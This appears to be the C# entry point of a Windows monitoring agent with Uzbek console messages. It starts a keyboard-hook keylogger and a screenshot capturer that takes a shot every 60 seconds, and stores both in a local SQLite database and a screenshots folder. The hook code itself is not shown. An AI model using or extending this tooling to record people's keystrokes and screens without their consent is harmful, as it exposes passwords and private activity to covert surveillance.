using System.Windows.Forms;
using Agent.Core.Interfaces;
using Agent.Core.Storage;
using Agent.KeyLogger;
using Agent.Screenshot;

string baseDir = Path.Combine(
    Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "MyAgent"
);

Directory.CreateDirectory(baseDir);

string dbPath = Path.Combine(baseDir, "myagent.db");
string shotsDir = Path.Combine(baseDir, "screenshots");

IEventStore store = new SqliteEventStore(dbPath);

List<IAgentModule> modules = [
    new KeyBoardHook(store),
    new ScreenshotCapturer(store, shotsDir, intervalSeconds: 60),
];

foreach (var m in modules)
{
    m.Start();
    Console.WriteLine($"[+] {m.Name} ishga tushdi");
}

Console.WriteLine($"Agent ishlayapti. DB: {dbPath}");
Console.WriteLine("To'xtatish uchun Ctrl + C ni bosing...");

Console.CancelKeyPress += (s, e) =>
{
    e.Cancel = true;
    foreach (var m in modules)
    {
        m.Stop();
        Console.WriteLine($"[-] {m.Name} to'xtadi");
    }
    Application.Exit();
};

Application.Run();